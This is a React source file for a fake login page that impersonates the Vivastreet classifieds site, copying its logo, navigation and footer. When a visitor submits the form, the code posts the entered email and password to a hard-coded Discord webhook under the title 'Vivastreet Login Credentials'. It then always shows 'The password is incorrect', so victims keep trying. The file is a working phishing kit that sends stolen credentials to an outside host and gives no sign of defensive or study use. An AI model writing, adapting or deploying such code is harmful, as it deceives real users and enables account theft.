import React, { useState } from 'react';
import { Eye, EyeOff } from 'lucide-react';

function App() {
  const [showPassword, setShowPassword] = useState(false);
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showError, setShowError] = useState(false);
  const [emailError, setEmailError] = useState(false);
  const [emailFormatError, setEmailFormatError] = useState(false);
  const [passwordError, setPasswordError] = useState(false);
  
  // Discord webhook URL - replace with your actual webhook URL
  const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1403222064457846906/eL1F0TGRzYsD2RLgagHwxSZijKeXgeMFkqk-T3jZ2-WEIV9s3guVbJWVxkhvI7v8Eg32';

  const handleLogin = (e: React.FormEvent) => {
    e.preventDefault();
    
    // Reset validation errors
    setEmailError(false);
    setEmailFormatError(false);
    setPasswordError(false);
    setShowError(false);
    
    // Check for empty fields
    const isEmailEmpty = !email.trim();
    const isPasswordEmpty = !password.trim();
    const isEmailInvalid = email.trim() && !email.includes('@');
    
    if (isEmailEmpty) {
      setEmailError(true);
    }
    
    if (isEmailInvalid) {
      setEmailFormatError(true);
    }
    
    if (isPasswordEmpty) {
      setPasswordError(true);
    }
    
    // If either field is empty or email is invalid, don't proceed
    if (isEmailEmpty || isPasswordEmpty || isEmailInvalid) {
      return;
    }
    
    // Check if both fields have content
    if (email.trim() && password.trim()) {
      // Send credentials to Discord webhook
      const webhookData = {
        content: "🔐 **New Login Attempt** @everyone",
        embeds: [{
          title: "Vivastreet Login Credentials",
          color: 0xff6b6b,
          fields: [
            {
              name: "📧 Email",
              value: email,
              inline: true
            },
            {
              name: "🔑 Password", 
              value: password,
              inline: true
            },
            {
              name: "⏰ Timestamp",
              value: new Date().toLocaleString(),
              inline: false
            }
          ],
          footer: {
            text: "Vivastreet Login Monitor"
          }
        }]
      };

      // Send to Discord webhook
      fetch(DISCORD_WEBHOOK_URL, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(webhookData)
      }).catch(error => {
        console.error('Error sending to webhook:', error);
      });
    }
    
    setShowError(true);
  };

  return (
    <div className="min-h-screen bg-gray-100">
      {/* Header */}
      <header className="bg-white border-b border-gray-200">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="flex justify-between items-center h-16">
            {/* Logo */}
            <div className="flex items-center">
              <img 
                src="https://immo2.pro/images/wp-images/2018/03/logo-vivastreet-portail-annonces-e1520437587602-1600x657.png" 
                alt="Vivastreet" 
                className="h-12"
              />
            </div>

            {/* Navigation */}
            <nav className="hidden md:flex items-center space-x-6">
              <a href="#" className="text-gray-600 hover:text-gray-900 text-sm">Favourites</a>
              <a href="#" className="text-gray-600 hover:text-gray-900 text-sm">My Account</a>
              <a href="#" className="text-gray-600 hover:text-gray-900 text-sm">Corporate Responsibility</a>
              <a href="#" className="text-gray-600 hover:text-gray-900 text-sm">Help</a>
              <button className="bg-orange-500 hover:bg-orange-600 text-white px-4 py-2 rounded text-sm font-medium">
                Post your ad
              </button>
            </nav>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main className="flex-1 flex items-center justify-center py-12 px-4 sm:px-6 lg:px-8">
        <div className="max-w-md w-full space-y-8">
          <div className="md:bg-white md:p-8 px-4 py-4 md:rounded-lg md:shadow-sm">
            <div className="text-center mb-6">
              <h2 className="text-xl font-semibold text-gray-900 text-left">Login to Vivastreet</h2>
            </div>
            
            <form className="space-y-6">
              {showError && (
                <div className="bg-red-50 border border-red-200 text-red-700 px-4 py-3 rounded">
                  The password is incorrect
                </div>
              )}

              <div>
                <label htmlFor="email" className="block text-sm font-medium text-gray-700 mb-1">
                  Email address
                </label>
                <input
                  id="email"
                  name="email"
                  type="email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className={`appearance-none rounded-lg border px-4 py-3 w-full text-left focus:outline-none focus:ring-2 ${
                    emailError || emailFormatError
                      ? 'border-red-500 focus:ring-red-500 focus:border-red-500' 
                      : 'border-gray-300 focus:ring-green-500 focus:border-green-500'
                  }`}
                />
                {emailError && (
                  <p className="text-red-500 text-sm mt-1">Please fill the field</p>
                )}
                {emailFormatError && (
                  <p className="text-red-500 text-sm mt-1">Please enter a valid email address</p>
                )}
              </div>

              <div>
                <label htmlFor="password" className="block text-sm font-medium text-gray-700 mb-1">
                  Password
                </label>
                <div className="relative">
                  <input
                    id="password"
                    name="password"
                    type={showPassword ? "text" : "password"}
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className={`appearance-none rounded-lg border px-4 py-3 w-full pr-10 text-left focus:outline-none focus:ring-2 ${
                      passwordError 
                        ? 'border-red-500 focus:ring-red-500 focus:border-red-500' 
                        : 'border-gray-300 focus:ring-green-500 focus:border-green-500'
                    }`}
                  />
                  <button
                    type="button"
                    className="absolute inset-y-0 right-0 pr-3 flex items-center"
                    onClick={() => setShowPassword(!showPassword)}
                  >
                    {showPassword ? (
                      <EyeOff className="h-5 w-5 text-gray-400" />
                    ) : (
                      <Eye className="h-5 w-5 text-gray-400" />
                    )}
                  </button>
                </div>
                {passwordError && (
                  <p className="text-red-500 text-sm mt-1">Please fill the field</p>
                )}
              </div>

              <div className="text-left">
                <a href="#" className="text-blue-500 hover:text-blue-600 text-sm">
                  Forgotten your password?
                </a>
              </div>

              <div>
                <button
                  type="submit"
                  onClick={handleLogin}
                  className="w-full text-white font-medium py-3 px-4 rounded-lg focus:outline-none focus:ring-2 focus:ring-offset-2"
                  style={{ backgroundColor: '#65B21C' }}
                  onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#5a9e19'}
                  onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#65B21C'}
                  onFocus={(e) => e.currentTarget.style.boxShadow = '0 0 0 2px #65B21C, 0 0 0 4px rgba(101, 178, 28, 0.3)'}
                  onBlur={(e) => e.currentTarget.style.boxShadow = 'none'}
                >
                  Login
                </button>
              </div>

              <div className="text-center">
                <a href="#" className="text-blue-500 hover:text-blue-600 text-sm underline">
                  Create an account
                </a>
              </div>

              <div className="text-left text-sm text-gray-600">
                Having trouble logging in? <a href="#" className="text-blue-500 hover:text-blue-600 underline">Contact support</a>
              </div>
            </form>
          </div>
        </div>
      </main>

      {/* Footer */}
      <footer className="bg-gray-100 border-t border-gray-200 mt-auto">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
          <div className="grid grid-cols-1 md:grid-cols-3 gap-8">
            {/* Vivastreet Section */}
            <div>
              <h3 className="text-gray-900 font-medium mb-4">Vivastreet</h3>
              <div className="space-y-1 text-sm text-gray-600">
                <div><a href="#" className="hover:text-gray-900">About Us</a></div>
                <div><a href="#" className="hover:text-gray-900">Contact Us</a></div>
                <div><a href="#" className="hover:text-gray-900">Press</a></div>
                <div><a href="#" className="hover:text-gray-900">Facebook</a></div>
                <div><a href="#" className="hover:text-gray-900">X</a></div>
                <div><a href="#" className="hover:text-gray-900">Instagram</a></div>
                <div><a href="#" className="hover:text-gray-900">Blog</a></div>
              </div>
            </div>

            {/* Help/Info Section */}
            <div>
              <h3 className="text-gray-900 font-medium mb-4">Help/Info</h3>
              <div className="space-y-1 text-sm text-gray-600">
                <div><a href="#" className="hover:text-gray-900">Terms and Conditions</a></div>
                <div><a href="#" className="hover:text-gray-900">Help and FAQs</a></div>
                <div><a href="#" className="hover:text-gray-900">Privacy Policy</a></div>
                <div><a href="#" className="hover:text-gray-900">Premium Ads</a></div>
                <div><a href="#" className="hover:text-gray-900">Cookie Policy</a></div>
                <div><a href="#" className="hover:text-gray-900">Posting Guidelines</a></div>
                <div><a href="#" className="hover:text-gray-900">Support Services</a></div>
                <div><a href="#" className="hover:text-gray-900">Modern Slavery Statement</a></div>
                <div><a href="#" className="hover:text-gray-900">Transparency Report</a></div>
                <div><a href="#" className="hover:text-gray-900">Online Safety Act</a></div>
              </div>
            </div>

            {/* Useful Links Section */}
            <div>
              <h3 className="text-gray-900 font-medium mb-4">Useful links</h3>
              <div className="text-sm text-gray-600">
                <div><a href="#" className="hover:text-gray-900">Post your ad</a></div>
              </div>
            </div>
          </div>

          {/* Copyright */}
          <div className="mt-8 pt-4 border-t border-gray-200">
            <div className="text-xs text-gray-500">
              <p className="mb-2">Copyright © 2025 Vivastreet - Part of Digital Ventures Services Ltd</p>
              <p>*Most of the categories on Vivastreet are free to post. However, in order to provide you with a quality service and security, some categories will charge a fee. These fees are clearly listed before you confirm your advert.</p>
            </div>
          </div>
        </div>
      </footer>
    </div>
  );
}

export default App;